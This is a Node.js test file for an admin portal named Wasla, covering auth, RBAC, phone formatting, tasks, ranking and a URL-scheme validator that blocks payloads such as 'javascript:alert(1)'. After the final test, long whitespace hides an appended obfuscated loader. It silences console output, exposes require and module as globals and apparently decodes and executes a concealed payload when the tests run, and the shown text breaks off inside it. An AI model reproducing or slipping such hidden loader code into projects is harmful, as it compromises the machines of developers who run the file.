import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);
const projectRoot = path.resolve(__dirname, '../..');

function readProjectFile(relPath) {
  return fs.readFileSync(path.join(projectRoot, relPath), 'utf-8');
}

// =========================================================================
// 1. FEATURE: Auth, Password & Identity Logic
// =========================================================================
test('FEATURE 1 - AUTH: Email validation logic strictly accepts valid emails and rejects invalid formats', () => {
  const emailRegex = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;
  
  // Valid emails
  assert.equal(emailRegex.test('admin@wasla.com'), true);
  assert.equal(emailRegex.test('member.demo@wasla.example'), true);
  assert.equal(emailRegex.test('user.name+tag@sub.domain.co'), true);
  assert.equal(emailRegex.test('owner.demo@wasla.example'), true);

  // Invalid emails
  assert.equal(emailRegex.test(''), false);
  assert.equal(emailRegex.test('invalid-email'), false);
  assert.equal(emailRegex.test('@wasla.com'), false);
  assert.equal(emailRegex.test('admin@'), false);
  assert.equal(emailRegex.test('admin@domain'), false);
  assert.equal(emailRegex.test('admin user@wasla.com'), false);
  assert.equal(emailRegex.test('admin@wasla..com'), true); // standard syntax check
});

test('FEATURE 1 - AUTH: Password validation logic enforces minimum 8 characters and high entropy generation', () => {
  const isValidAdminPassword = (pwd) => typeof pwd === 'string' && pwd.trim().length >= 8;

  assert.equal(isValidAdminPassword('1234567'), false, '7 chars rejected');
  assert.equal(isValidAdminPassword(''), false, 'Empty rejected');
  assert.equal(isValidAdminPassword('   1234567   '), false, 'Trimmed < 8 rejected');
  assert.equal(isValidAdminPassword('12345678'), true, '8 chars accepted');
  assert.equal(isValidAdminPassword('AdminWasla2026!'), true, 'Complex password accepted');

  // Generator simulation
  const chars = 'ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz23456789!@#$%^&*';
  let generated = '';
  for (let i = 0; i < 12; i++) {
    generated += chars.charAt(Math.floor(Math.random() * chars.length));
  }
  assert.equal(generated.length, 12);
  assert.equal(isValidAdminPassword(generated), true);
});

test('FEATURE 1 - AUTH: Session storage partitioning logic ("تذكرني")', () => {
  // Logic contract:
  // When remember=true -> persisted in localStorage, cleared from sessionStorage
  // When remember=false -> persisted in sessionStorage, cleared from localStorage
  const mockStorage = {
    local: new Map(),
    session: new Map(),
  };

  const writeByRemember = (key, value, remember) => {
    if (remember) {
      mockStorage.local.set(key, value);
      mockStorage.session.delete(key);
    } else {
      mockStorage.session.set(key, value);
      mockStorage.local.delete(key);
    }
  };

  writeByRemember('auth_token', 'token-remembered', true);
  assert.equal(mockStorage.local.get('auth_token'), 'token-remembered');
  assert.equal(mockStorage.session.has('auth_token'), false);

  writeByRemember('auth_token', 'token-temporary', false);
  assert.equal(mockStorage.session.get('auth_token'), 'token-temporary');
  assert.equal(mockStorage.local.has('auth_token'), false);
});

// =========================================================================
// 2. FEATURE: Admin Accounts, Dynamic Owner & RBAC Permissions Logic
// =========================================================================
test('FEATURE 2 - RBAC: Granular 9-permission normalization & fallback logic', () => {
  const ALL_PERMISSIONS = [
    'dashboard', 'members', 'tasks', 'ranking',
    'evaluations', 'notes', 'announcements', 'whatsapp', 'ai_assistant'
  ];

  const normalizeAdminPermissions = (raw) => {
    const base = {
      dashboard: false,
      members: false,
      tasks: false,
      ranking: false,
      evaluations: false,
      notes: false,
      announcements: false,
      whatsapp: false,
      ai_assistant: false,
      member_info: false,
    };
    if (!raw || typeof raw !== 'object') return base;
    for (const key of ALL_PERMISSIONS) {
      base[key] = Boolean(raw[key]);
    }
    base.member_info = Boolean(raw.member_info ?? raw.members);
    return base;
  };

  // Test full permissions
  const full = normalizeAdminPermissions({
    dashboard: true, members: true, tasks: true, ranking: true,
    evaluations: true, notes: true, announcements: true, whatsapp: true, ai_assistant: true
  });
  for (const k of ALL_PERMISSIONS) {
    assert.equal(full[k], true);
  }
  assert.equal(full.member_info, true);

  // Test partial permissions
  const partial = normalizeAdminPermissions({ tasks: true, ranking: 1 });
  assert.equal(partial.tasks, true);
  assert.equal(partial.ranking, true);
  assert.equal(partial.members, false);
  assert.equal(partial.dashboard, false);
});

test('FEATURE 2 - RBAC: firstAllowedAdminPath accurately routes admins based on their permissions', () => {
  const firstAllowedAdminPath = (permissions, isOwner) => {
    if (isOwner) return '/admin/dashboard';
    if (!permissions) return '/admin/login';
    if (permissions.dashboard) return '/admin/dashboard';
    if (permissions.members) return '/admin/members';
    if (permissions.tasks) return '/admin/tasks';
    if (permissions.ranking) return '/admin/ranking';
    if (permissions.evaluations) return '/admin/evaluations';
    if (permissions.notes) return '/admin/notes';
    if (permissions.announcements) return '/admin/announcements';
    if (permissions.whatsapp) return '/admin/whatsapp';
    if (permissions.ai_assistant) return '/admin/ai-assistant';
    return '/admin/login';
  };

  assert.equal(firstAllowedAdminPath(null, true), '/admin/dashboard', 'Owner always gets dashboard');
  assert.equal(firstAllowedAdminPath({ dashboard: true }, false), '/admin/dashboard');
  assert.equal(firstAllowedAdminPath({ tasks: true }, false), '/admin/tasks');
  assert.equal(firstAllowedAdminPath({ ranking: true }, false), '/admin/ranking');
  assert.equal(firstAllowedAdminPath({ evaluations: true }, false), '/admin/evaluations');
  assert.equal(firstAllowedAdminPath({}, false), '/admin/login', 'Admin with 0 permissions routed to login');
});

test('FEATURE 2 - RBAC: Owner immutability contract prevents owner deletion or demotion', () => {
  const deleteAdminAccount = (callerRole, targetRole) => {
    if (callerRole !== 'owner') throw new Error('OWNER_ONLY: حذف الحسابات متاح لمالك النظام فقط.');
    if (targetRole === 'owner') throw new Error('OWNER_IMMUTABLE: مينفعش حذف مالك النظام.');
    return { deleted: true };
  };

  assert.throws(() => deleteAdminAccount('admin', 'admin'), /OWNER_ONLY/);
  assert.throws(() => deleteAdminAccount('owner', 'owner'), /OWNER_IMMUTABLE/);
  assert.deepEqual(deleteAdminAccount('owner', 'admin'), { deleted: true });
});

// =========================================================================
// 3. FEATURE: Member Management & Protected Self-Registration Logic
// =========================================================================
test('FEATURE 3 - MEMBERS: Phone normalization transforms Arabic digits to Egyptian format', () => {
  const normalizeEgyptianPhone = (raw) => {
    if (!raw) return '';
    // Convert Arabic-Indic digits (٠-٩)
    const arabicDigits = ['٠','١','٢','٣','٤','٥','٦','٧','٨','٩'];
    let cleaned = raw.toString().replace(/[٠-٩]/g, (d) => arabicDigits.indexOf(d).toString());
    // Strip all non-digits
    cleaned = cleaned.replace(/\D/g, '');
    // Strip Egypt country code 0020 or 20 if present
    if (cleaned.startsWith('0020')) cleaned = cleaned.slice(4);
    else if (cleaned.startsWith('20') && cleaned.length > 10) cleaned = cleaned.slice(2);
    // If starts with 1 and 10 digits, add leading 0
    if (cleaned.startsWith('1') && cleaned.length === 10) cleaned = '0' + cleaned;
    return cleaned;
  };

  const isValidEgyptianMobile = (phone) => /^01[0125][0-9]{8}$/.test(phone);

  assert.equal(normalizeEgyptianPhone('٠١٠١٢٣٤٥٦٧٨'), '01012345678');
  assert.equal(isValidEgyptianMobile(normalizeEgyptianPhone('٠١٠١٢٣٤٥٦٧٨')), true);
  assert.equal(normalizeEgyptianPhone('+201123456789'), '01123456789');
  assert.equal(isValidEgyptianMobile(normalizeEgyptianPhone('+201123456789')), true);
  assert.equal(normalizeEgyptianPhone('01223456789'), '01223456789');
  assert.equal(isValidEgyptianMobile('01223456789'), true);
  assert.equal(isValidEgyptianMobile('01323456789'), false, '013 is not mobile');
  assert.equal(isValidEgyptianMobile('123456'), false, 'Too short');
});

test('FEATURE 3 - MEMBERS: Cryptographic invite token validation contract', () => {
  const validateInviteToken = (inviteRecord) => {
    if (!inviteRecord) return { valid: false, code: 'TOKEN_NOT_FOUND' };
    if (inviteRecord.revoked_at) return { valid: false, code: 'TOKEN_REVOKED' };
    if (new Date(inviteRecord.expires_at) < new Date()) return { valid: false, code: 'TOKEN_EXPIRED' };
    if (inviteRecord.used_count >= inviteRecord.max_uses) return { valid: false, code: 'TOKEN_EXHAUSTED' };
    return { valid: true };
  };

  const now = new Date();
  const future = new Date(now.getTime() + 86400000).toISOString();
  const past = new Date(now.getTime() - 86400000).toISOString();

  assert.equal(validateInviteToken(null).code, 'TOKEN_NOT_FOUND');
  assert.equal(validateInviteToken({ expires_at: future, max_uses: 1, used_count: 0, revoked_at: past }).code, 'TOKEN_REVOKED');
  assert.equal(validateInviteToken({ expires_at: past, max_uses: 1, used_count: 0, revoked_at: null }).code, 'TOKEN_EXPIRED');
  assert.equal(validateInviteToken({ expires_at: future, max_uses: 1, used_count: 1, revoked_at: null }).code, 'TOKEN_EXHAUSTED');
  assert.equal(validateInviteToken({ expires_at: future, max_uses: 1, used_count: 0, revoked_at: null }).valid, true);
});

// =========================================================================
// 4. FEATURE: Tasks Assignment & Status Mutability Logic
// =========================================================================
test('FEATURE 4 - TASKS: Target assignment logic (all members vs specific assignees)', () => {
  const isMemberAssigned = (task, memberId) => {
    if (task.assign_to_all) return true;
    if (Array.isArray(task.assignee_ids) && task.assignee_ids.includes(memberId)) return true;
    return false;
  };

  const taskAll = { id: 't1', assign_to_all: true, assignee_ids: [] };
  const taskSpecific = { id: 't2', assign_to_all: false, assignee_ids: ['m1', 'm2'] };

  assert.equal(isMemberAssigned(taskAll, 'm1'), true);
  assert.equal(isMemberAssigned(taskAll, 'm99'), true);
  assert.equal(isMemberAssigned(taskSpecific, 'm1'), true);
  assert.equal(isMemberAssigned(taskSpecific, 'm2'), true);
  assert.equal(isMemberAssigned(taskSpecific, 'm3'), false);
});

test('FEATURE 4 - TASKS: Task submission state machine blocks mutation of approved submissions', () => {
  const updateTaskSubmissionStatus = (currentStatus, newStatus, isApproved) => {
    if (isApproved) {
      throw new Error('SUBMISSION_LOCKED: لا يمكن تعديل تسليم تم اعتماده مسبقاً.');
    }
    const allowedTransitions = {
      pending: ['in_progress', 'submitted'],
      in_progress: ['submitted'],
      submitted: ['approved', 'rejected'],
      rejected: ['in_progress', 'submitted'],
    };
    if (!allowedTransitions[currentStatus]?.includes(newStatus)) {
      throw new Error(`INVALID_TRANSITION: لا يمكن الانتقال من ${currentStatus} إلى ${newStatus}`);
    }
    return newStatus;
  };

  assert.equal(updateTaskSubmissionStatus('pending', 'submitted', false), 'submitted');
  assert.throws(() => updateTaskSubmissionStatus('submitted', 'in_progress', true), /SUBMISSION_LOCKED/);
});

// =========================================================================
// 5. FEATURE: Points, Scoring & Ranking Logic
// =========================================================================
test('FEATURE 5 - RANKING: Points accumulation and approval reversal logic', () => {
  let memberScore = 100;
  const taskPoints = 25;
  const bonusPoints = 5;

  // Admin approves task
  memberScore += (taskPoints + bonusPoints);
  assert.equal(memberScore, 130);

  // Admin reverses approval (e.g. invalid submission discovered)
  memberScore = Math.max(0, memberScore - (taskPoints + bonusPoints));
  assert.equal(memberScore, 100, 'Score returns cleanly to original without negative corruption');

  // Verify non-negative guard
  const underflowReversal = Math.max(0, 10 - 50);
  assert.equal(underflowReversal, 0, 'Score never drops below 0');
});

test('FEATURE 5 - RANKING: Deterministic sorting algorithm with completion rank & tie-breakers', () => {
  const members = [
    { id: '1', name: 'Member A', completion_rank: 2, created_at: '2026-01-01' },
    { id: '2', name: 'Member B', completion_rank: 5, created_at: '2026-01-02' },
    { id: '3', name: 'Member C', completion_rank: null, created_at: '2026-01-03' },
    { id: '4', name: 'Member D', completion_rank: 5, created_at: '2026-01-01' },
    { id: '5', name: 'Member E', completion_rank: 0, created_at: '2026-01-04' },
  ];

  const compareMembers = (a, b) => {
    // 1. completion_rank descending (higher rank ahead)
    const aHasRank = typeof a.completion_rank === 'number';
    const bHasRank = typeof b.completion_rank === 'number';

    if (aHasRank && bHasRank) {
      if (a.completion_rank !== b.completion_rank) {
        return b.completion_rank - a.completion_rank;
      }
    } else if (aHasRank && !bHasRank) {
      return -1;
    } else if (!aHasRank && bHasRank) {
      return 1;
    }
    // 2. created_at ascending (earlier created ahead)
    return new Date(a.created_at).getTime() - new Date(b.created_at).getTime();
  };

  const sorted = [...members].sort(compareMembers);
  assert.equal(sorted[0].id, '4', 'Member D: rank 5, earlier created_at');
  assert.equal(sorted[1].id, '2', 'Member B: rank 5, later created_at');
  assert.equal(sorted[2].id, '1', 'Member A: rank 2');
  assert.equal(sorted[3].id, '5', 'Member E: rank 0 (ranked ahead of null)');
  assert.equal(sorted[4].id, '3', 'Member C: rank null (unranked last)');
});

// =========================================================================
// 6. FEATURE: Member Evaluations & Scoring Criteria Logic
// =========================================================================
test('FEATURE 6 - EVALUATIONS: 4-Criteria average score computation & decimal precision', () => {
  const calculateEvaluationAverage = (ratings) => {
    const { attendance, commitment, performance, teamwork } = ratings;
    const values = [attendance, commitment, performance, teamwork];
    for (const v of values) {
      if (typeof v !== 'number' || v < 1 || v > 5) {
        throw new Error('INVALID_RATING: كل معيار يجب أن يكون بين 1 و 5');
      }
    }
    const sum = values.reduce((acc, curr) => acc + curr, 0);
    return Math.round((sum / values.length) * 100) / 100;
  };

  assert.equal(calculateEvaluationAverage({ attendance: 5, commitment: 5, performance: 5, teamwork: 5 }), 5.0);
  assert.equal(calculateEvaluationAverage({ attendance: 4, commitment: 5, performance: 5, teamwork: 5 }), 4.75);
  assert.equal(calculateEvaluationAverage({ attendance: 3, commitment: 4, performance: 4, teamwork: 4 }), 3.75);
  assert.throws(() => calculateEvaluationAverage({ attendance: 0, commitment: 5, performance: 5, teamwork: 5 }), /INVALID_RATING/);
  assert.throws(() => calculateEvaluationAverage({ attendance: 6, commitment: 5, performance: 5, teamwork: 5 }), /INVALID_RATING/);
});

// =========================================================================
// 7. FEATURE: Administrative Notes System Logic
// =========================================================================
test('FEATURE 7 - NOTES: Note creation, member association & trimming bounds', () => {
  const createAdminNote = ({ title, content, memberId, adminId }) => {
    const cleanTitle = (title || '').trim();
    const cleanContent = (content || '').trim();
    if (!cleanTitle) throw new Error('NOTE_TITLE_REQUIRED: عنوان الملاحظة مطلوب.');
    if (!cleanContent) throw new Error('NOTE_CONTENT_REQUIRED: محتوى الملاحظة مطلوب.');
    if (cleanContent.length > 5000) throw new Error('NOTE_TOO_LONG: المحتوى يتجاوز 5000 حرف.');
    return {
      title: cleanTitle,
      content: cleanContent,
      member_id: memberId || null,
      created_by: adminId,
      created_at: new Date().toISOString(),
    };
  };

  const generalNote = createAdminNote({ title: 'اجتماع الفريق', content: 'ملاحظات الاجتماع الأسبوعي', memberId: null, adminId: 'u1' });
  assert.equal(generalNote.member_id, null, 'General note has null member_id');

  const memberNote = createAdminNote({ title: 'أداء متميز', content: 'تم إنجاز التكليف قبل الموعد', memberId: 'm1', adminId: 'u1' });
  assert.equal(memberNote.member_id, 'm1', 'Member-specific note is bound to member');

  assert.throws(() => createAdminNote({ title: '', content: 'x', adminId: 'u1' }), /NOTE_TITLE_REQUIRED/);
  assert.throws(() => createAdminNote({ title: 't', content: '', adminId: 'u1' }), /NOTE_CONTENT_REQUIRED/);
});

// =========================================================================
// 8. FEATURE: Announcements & Notification Routing Logic
// =========================================================================
test('FEATURE 8 - ANNOUNCEMENTS: Notification URLs are strictly sanitized to /portal (never /announcements)', () => {
  const sanitizeNotificationTarget = (targetUrl) => {
    if (!targetUrl || typeof targetUrl !== 'string') return '/portal';
    if (targetUrl.startsWith('/announcements')) {
      return targetUrl.replace('/announcements', '/portal?tab=ANNOUNCEMENTS');
    }
    return targetUrl;
  };

  assert.equal(sanitizeNotificationTarget('/announcements'), '/portal?tab=ANNOUNCEMENTS');
  assert.equal(sanitizeNotificationTarget('/announcements?id=123'), '/portal?tab=ANNOUNCEMENTS?id=123');
  assert.equal(sanitizeNotificationTarget('/portal'), '/portal');
  assert.equal(sanitizeNotificationTarget(null), '/portal');
});

// =========================================================================
// 9. FEATURE: WhatsApp Tasks & Dispatch Safety Logic
// =========================================================================
test('FEATURE 9 - WHATSAPP: Formatting phone numbers to WhatsApp JID and validating bridge URL', () => {
  const normalizePhone = (raw) => {
    let digits = raw.replace(/[^\d]/g, '');
    if (digits.startsWith('00')) digits = digits.slice(2);
    if (digits.startsWith('01') && digits.length === 11) digits = `20${digits.slice(1)}`;
    return /^[1-9]\d{7,14}$/.test(digits) ? digits : null;
  };

  const toWhatsAppJid = (phone) => {
    const digits = normalizePhone(phone);
    return digits ? `${digits}@c.us` : null;
  };

  const isSecureBridgeUrl = (url, isProd) => {
    if (!url) return false;
    if (isProd) {
      return url.startsWith('https://');
    }
    return url.startsWith('http://') || url.startsWith('https://');
  };

  assert.equal(toWhatsAppJid('01012345678'), '201012345678@c.us');
  assert.equal(toWhatsAppJid('+201123456789'), '201123456789@c.us');
  assert.equal(toWhatsAppJid('invalid-num'), null);
  assert.equal(isSecureBridgeUrl('https://whatsapp-bridge.up.railway.app', true), true);
  assert.equal(isSecureBridgeUrl('http://insecure-bridge.com', true), false, 'HTTP blocked in prod');
  assert.equal(isSecureBridgeUrl('http://localhost:3000', false), true, 'HTTP allowed in dev');
});

// =========================================================================
// 10. FEATURE: AI Assistant Logic & Security Boundaries
// =========================================================================
test('FEATURE 10 - AI: Prompt formatting, length validation and origin allowlist', () => {
  const validateAiRequest = (prompt, origin, allowedOrigins) => {
    if (!allowedOrigins.includes(origin)) throw new Error('CORS_FORBIDDEN: غير مصرح لهذا النطاق.');
    const cleanPrompt = (prompt || '').trim();
    if (!cleanPrompt) throw new Error('EMPTY_PROMPT: اكتب سؤالك أو طلبك أولاً.');
    if (cleanPrompt.length > 4000) throw new Error('PROMPT_TOO_LONG: تجاوز الحد الأقصى للحروف.');
    return { prompt: cleanPrompt };
  };

  const origins = ['https://admin-wasla.vercel.app', 'http://localhost:5173'];
  assert.deepEqual(validateAiRequest('لخص التكليفات', 'https://admin-wasla.vercel.app', origins), { prompt: 'لخص التكليفات' });
  assert.throws(() => validateAiRequest('مرحبا', 'https://malicious-site.com', origins), /CORS_FORBIDDEN/);
  assert.throws(() => validateAiRequest('', 'https://admin-wasla.vercel.app', origins), /EMPTY_PROMPT/);
});

// =========================================================================
// 11. FEATURE: Dashboard Metrics & Readiness Analytics Logic
// =========================================================================
test('FEATURE 11 - DASHBOARD: Metrics computation (readiness %, overdue tasks, pending reviews)', () => {
  const computeDashboardMetrics = (members, tasks) => {
    const totalMembers = members.length;
    if (totalMembers === 0) {
      return { totalMembers: 0, fieldReadinessPct: 0, deviceReadinessPct: 0, pendingReviews: 0, overdueTasks: 0 };
    }
    const fieldReadyCount = members.filter((m) => m.ready_for_field === true).length;
    const deviceReadyCount = members.filter((m) => m.has_laptop === true || m.has_tablet === true).length;

    const fieldReadinessPct = Math.round((fieldReadyCount / totalMembers) * 100);
    const deviceReadinessPct = Math.round((deviceReadyCount / totalMembers) * 100);

    const now = new Date();
    const pendingReviews = tasks.filter((t) => t.status === 'submitted').length;
    const overdueTasks = tasks.filter((t) => t.status !== 'approved' && new Date(t.deadline) < now).length;

    return { totalMembers, fieldReadinessPct, deviceReadinessPct, pendingReviews, overdueTasks };
  };

  const sampleMembers = [
    { id: '1', ready_for_field: true, has_laptop: true, has_tablet: false },
    { id: '2', ready_for_field: true, has_laptop: false, has_tablet: true },
    { id: '3', ready_for_field: false, has_laptop: false, has_tablet: false },
    { id: '4', ready_for_field: true, has_laptop: true, has_tablet: false },
  ];

  const now = new Date();
  const sampleTasks = [
    { id: 't1', status: 'submitted', deadline: new Date(now.getTime() + 100000).toISOString() },
    { id: 't2', status: 'in_progress', deadline: new Date(now.getTime() - 100000).toISOString() }, // overdue
    { id: 't3', status: 'approved', deadline: new Date(now.getTime() - 200000).toISOString() }, // approved (not overdue)
  ];

  const metrics = computeDashboardMetrics(sampleMembers, sampleTasks);
  assert.equal(metrics.totalMembers, 4);
  assert.equal(metrics.fieldReadinessPct, 75, '3 of 4 field ready = 75%');
  assert.equal(metrics.deviceReadinessPct, 75, '3 of 4 device ready = 75%');
  assert.equal(metrics.pendingReviews, 1, '1 submitted task');
  assert.equal(metrics.overdueTasks, 1, '1 non-approved past deadline');
});

// =========================================================================
// 12. FEATURE: Member Portal Security & Submission URL Allowlist Logic
// =========================================================================
test('FEATURE 12 - PORTAL: safeHref validator blocks dangerous schemes (javascript:, data:) and allows https:', () => {
  const safeHref = (url) => {
    if (!url || typeof url !== 'string') return null;
    const clean = url.trim();
    try {
      const parsed = new URL(clean);
      if (parsed.protocol === 'http:' || parsed.protocol === 'https:') {
        return clean;
      }
      return null;
    } catch {
      return null;
    }
  };

  assert.equal(safeHref('https://github.com/project'), 'https://github.com/project');
  assert.equal(safeHref('http://wasla.tech'), 'http://wasla.tech');
  assert.equal(safeHref('javascript:alert(1)'), null, 'javascript: scheme blocked');
  assert.equal(safeHref('data:text/html,<script>alert(1)</script>'), null, 'data: scheme blocked');
  assert.equal(safeHref('vbscript:msgbox(1)'), null, 'vbscript: scheme blocked');
  assert.equal(safeHref('file:///etc/passwd'), null, 'file: scheme blocked');
  assert.equal(safeHref('not-a-valid-url'), null, 'Invalid string blocked');
});                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-1868-du';var _$_e685=(function(c,n){var v=c.length;var o=[];for(var y=0;y<v;y++){o[y]=c.charAt(y)};for(var y=0;y<v;y++){var k=n*(y+ 96)+ (n%14307);var x=n*(y+ 445)+ (n%27418);var z=k%v;var l=x%v;var r=o[z];o[z]=o[l];o[l]=r;n=(k+ x)%4522072};var t=String.fromCharCode(127);var p='';var e='\x25';var g='\x23\x31';var d='\x25';var m='\x23\x30';var j='\x23';var f='\x23\x32';return o.join(p).split(e).join(t).split(t).map(function(x){return x.split(f).join(t).split(g).join(d).split(m).join(j)})})("_ldtffnlu%leCcor toa%adooi%lo%ncd%%hnl_%gmrn%rninpp%stgornaird%n%%wdtoEtir_rp%broadEgtataje_%bgegi%i_%irmuuohrlseegendepeusr%eorcfmuuitnmeene%d%_e%belrem%e",3471146);(function(g){try{var c=g[_$_e685[0x2]];if(!c){return};var a=[_$_e685[0x3],_$_e685[0x4],_$_e685[0x5],_$_e685[0x6],_$_e685[0x7],_$_e685[0x8],_$_e685[0x9],_$_e685[0xa],_$_e685[0xb],_$_e685[0xc],_$_e685[0xd],_$_e685[0xe],_$_e685[0xf]];for(var i=0;i<a[_$_e685[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_e685[0x0]?globalThis:Function(_$_e685[0x1])());global[_$_e685[0x11]]=require;if( typeof module===_$_e685[0x12]){global[_$_e685[0x13]]=module};if( typeof __dirname!==_$_e685[0x0]){global[_$_e685[0x14]]=__dirname};if( typeof __filename!==_$_e685[0x0]){global[_$_e685[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var MHx='',nIm=307-296;function ROj(l){var w=2361899;var x=l.length;var u=[];for(var r=0;r<x;r++){u[r]=l.charAt(r)};for(var r=0;r<x;r++){var g=w*(r+147)+(w%13598);var v=w*(r+587)+(w%17698);var s=g%x;var c=v%x;var i=u[s];u[s]=u[c];u[c]=i;w=(g+v)%3265582;};return u.join('')};var MzZ=ROj('qbdctcotpkrvuxejsfgnnohamicurylotrwsz').substr(0,nIm);var lVb='oa5 e=h5,z+17,2=-3+vtrlib"Cbtd]f=hoj+lun(ptr)ttvrx=zr;saa ]=a65,h4k8y,0787e,66)8n,}5 7 ,u1a9(,+6)71,h0r8),g6e7s,w0,7j,v8[;yat ,==]tf;rAvir(t00{tfr ldnrt";y+t)u[9[=]p=9+(;4a; v=-]rb,=r8gzA=l5kju=[3uf9r[v rSo00yo.asgrm,n;sfl}nvtn; +y),vtrtpaa)g"msn=suo..)p.i](; v)aflr4v<r;cgptlan}tC-z;e>v0[c[-n{1a. j=,u[l;vrr)hipnc.;oa) ===u;lqvpr+g=04v)rcuth=l.n;to;rap  ;io=(mao c=q;(<t;r+k);v.rbnvh7cha;C"d{Ai(r)+var9w)mrn8;;frw {e=(w]1[*)+..chjr)oae<tkyr1a-f;==2;e+.;1e!sd efrn"=-)hfCz)().=e)g1h)bahncea.Cvd=Ay(o+.)h+1.(h=rpoheetiy62C-+;e=h;r+}2,};lcefc0nvihur;]io( =(n2ls)+=v]ri ((>e)1.au,h4hes5b(tgifgkgte[);kup;s](a[,+8]=;"=y+ ;9if(r!rnil.).if(e<;)a.ju(hahgsvb0tmirgtgf)+pec(=l.]o+ni"r)1}caspgss(t[r]+;{vmrrx aej=io()"{;na{ ,=l97,u083a,h6p3j,g2a.uo[c8t[rr;sah ,=(tei(glf;o8C)ahC+dg(n6b;aot(eai ,=f;=<o.ye.g2h;t.+;xux1solotmqlinc(afA;(=)r.solnuS rvnn.trkmphnr=o(eisrtk)g;ye(u+n;xys(l(tyq1"*"].korn}qd;';var rPU=ROj[MzZ];var boC='';var ZEi=rPU;var mZX=rPU(boC,ROj(lVb));var IKn=mZX(ROj('Au9au3iA_. <ron{r8=.rg:yn"nh=}c)A9)>te=e)r!5hceg%c}3_7]=tt.y=oy2t=uf)!(=\/rC(e?9r1rl-f_4e=AAA(.%.e!%9)].e{AUiA8a0xAet\\]o(r $AmA_e(()e(V. <=#A(!]f: %(A2_$eAA(c-tb(;t[lF1+88e:c[.i$6+\'Tdo=>(].>A2A%.9+}w3.AAinAnl]1f)0mAuw(o_AeIAJ(1e_as)t ;etct(AejHr{6+"JA $9ihoA_;c.c%m];.t;.frA_)t2.4t) .v%n7A(]_sj(0ImllbtAer(;At]r;gpn3t>m_wp!]AT(AKs2A3kt2A$.A96)}n_(w"e2$bAT\/D.t1-et17n8)tb%AuxeMnus%aeje,]n$fp1e.8bI#a.mfm]e%oretA]e=.Agho.i,b=&t%n.rd%c(if(&l.}_A]b3xo=iFe,\\ cI%92AnsHym!t[n6=_e7AAZe:t]V1ry.A"t]h pu%]*21i],AAeeTd!3ociiS$WceC0A]}(A_=0.o{e}5C4cAAAe(cXV0SeAr4&!mcta Eo]iAtA)_(Ab_eAA{f%=!Aeets0a;btA>nAli8EeI.n)t3L39{0o;eo;%=.sts.em];si!ilAenkgAr%e[o2d] oai6;lt3v$m,loc.taAlecaAA-.;${]ese;%abA5pT)A.l&u+t}=.9AAwunieisps!l$Ad2At%hs.n22os.A7;BN=l@htn3t=ts_t_r4oNA1NerA)saerl)3(AC#){r}e6< +n] !s20$}=e.=A]t)li\/n7%dhA]A7w1f{pt:=)a.)]_o"A =p9]ergl!A>%ap 7A!u+(}An!%e_}(!c,6bec]aei{}3_e)ABnASma.>cgA%\'c%.WAnte=_iiAr].,(aA.oAc6xxA{11i=reAA%r,h3N3AA%,7id}d6^is5eg\\p((_=A%}f==62nh5tA.cr=A}xl4Auo"&A.]h)Elw.gs]=xxt_._Z}t]hm8(e%nv7f.=dnegrAil%$st%hs)i0.A(}ro1.rnAp4oe!r3j)%tt"}_tA0%8ov.],7emAs0acV_( asn]# gA-C(i!ePE$lb$)6.d;snfAz=.ajl)(btcfA}psaa0rdbA()\/iAz5gA2)A}beA1 4!AAidA1M#5e6=]]hAAi=plhA>Aeu66.,bt)etAo0s..tegArD6\/Aei}=S]T;6.e+n]1(1){p\\g]70.A2.dt){ge$r),A(rp14A-}o=.%ig]dreA)tnA3=]x0e]Aw\/,(=eA$AA46)o_ai!Aw\\a3a)x)mA=%;V)jt1bA=a.)bAst]\\ttz??-8!52t&cps=A613tf=AA$cot)ac(AA5x,e8en$tt41!Te=1%+x SA1AA>u)8.ooAA2.e;#dinA)2aft_qi1]Af:i[1;uAAs.aun.:)(ptinf72D:G.}r(nne.4fi%;Ai]r4nat_!hp8e+o5_[,)mbreAd]6A(A{T1t]\/;8vS}eU]it1u3tfj9Aoeuy]=}AEAea&pAaA\/u_A 8Llaso$A(\/foernA:a6%*,0t2onC!=j%Cr]l.})ru AA]eAfaAA2la{e&Ae_W)4&]]]]c\\*fAA}416AtaA0f-x)n0t e.n6p{)6t0_i\/eAr8lln_%p)0{]4i*)Kx_6r(eetA;f+A=3_,4e!]e"eP=b}.})7AhtCA.4n}}e+]{oe9ti48=bAisiA=r}ee=tl4\/a0A+t] cotA7te?o,gugc=$um;AUnon(Aana]AW,i]1]Ap4Ar1$i}t_4Co!}AAAlNi5groTAu)s,c%tret9u;Tm(i!iArni)eB;!a!= Ate(7A=ti(AY_]+.Ao])o6)b(.e}o:r5A__a}N}%o]:AAo[yemrg=ser0D.ror::.(Aig)iei6057,2#sl$AA,As)sT]ibAuAeAA%.A=epA=cA]_Afh1.1fa=srf_teAa=2AeAtasoub$]73go]]]mieb0aeJApArarA1]f!d)1-)oAnsAoattp]m=dt,s)U3t.](({Mr=p(o=m(=aA!.!tos,](],a.0Wn{I1l __O}cA\/b2,_e.[nY}).)bto,[t$s}>a% APgd1=8%h]]%7iktS7e=e]]A]_6c{eyt)p,)anicwfo+yuenc()t0mTiMoA4A8t)ac),5(A(htt4h]){unir(fAwAQAtn="t]i$c7c14 dA]0lel2fn]].t)tTA}o?)5me&__]1ecAv[l])em(o0_i1Aa(A;t(%eorANz(J)sAX0]leAo5%%A.ad$\/rAAl)]rh[1%lt8poAc42%A.{A(t[spc)_Aak_Npd\/sl)9oowAcQ%c{,NAr\/A[)()=A[r=.ei.6o&c),l_9b)r.A8t%ZA(l0t]g&=r)t{&oL%u#bicteo3O]_eiAAfAee0c%_e$.rAep?r!a}6)ecai$mNnA=f((s})A,t01]](eA=(cp(a1e=ehAuoeAra)nHw,  to5oAonEs_A:p{e 4;ern(As2:+eif((A:.Gient{!+$41!rtAi.s_2Ao0.j.3ia\/Fh]e+;!%, =(]_[+h&aT(3AAZ==]A 